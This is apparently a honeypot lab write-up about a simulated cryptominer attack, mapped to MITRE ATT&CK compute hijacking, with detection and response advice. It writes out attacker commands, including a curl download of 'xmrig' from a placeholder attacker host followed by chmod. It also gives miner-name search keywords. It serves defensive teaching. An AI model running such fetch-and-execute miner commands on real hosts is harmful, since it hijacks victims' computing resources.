# Attack 8: Miner-style commands

| | |
|---|---|
| Data | SIMULATED, run by me in my own isolated lab |
| Log time | 2026-10-31, 16:04:55 to 16:08:36 |
| Session | `38b83be6391c` |

Cowrie log times in this lab read 5 hours ahead of real UTC, although they end in `Z`.

## What I did

I typed the commands a cryptominer attacker might use. No real miner exists in this lab and the web server was off. A first try with a wrong password is in session `26202dcad198`.

```bash
ssh <lab-account>@<vm-ip> -p 2222
curl -O http://<kali-ip>:8000/xmrig
chmod +x xmrig
```

## What the log showed

Login at 16:05:02, `curl` at 16:05:09 and `chmod` at 16:05:37. The shell answered `Could not resolve host` and then `No such file or directory`. There is no file download event. The idle session logged out by itself after 221442 ms in total.

## MITRE ATT&CK mapping

**[T1496.001 Resource Hijacking: Compute Hijacking](https://attack.mitre.org/techniques/T1496/001/)**, tactic **Impact**.

This means using the victim's CPU or GPU for the attacker's gain, most often to mine cryptocurrency. XMRig is a well-known miner. The mapping rests only on the file name in my commands. No mining took place.

## How a defender would spot it

**What to watch**

Known miner names such as `xmrig` in commands. On a real server, also long periods of high CPU use and connections to mining pools.

**How to check it**

Pull every event of the session and read them in order:

```bash
grep 38b83be6391c cowrie.json*
```

Search the `commands` column for `xmrig`, `minerd` or `stratum+tcp`.

**What could be a false alarm**

Security testing or research can use the same names. A renamed miner would avoid a name check completely.

**What to do**

- Isolate the host.
- Check processes and CPU use.
- Remove the miner and any scheduled job that restarts it.

**How to make it harder**

Limit outbound connections and alert on sustained high CPU use.

## Limits of this test

- No file was downloaded or run.
- I did not measure CPU use or see any mining traffic.
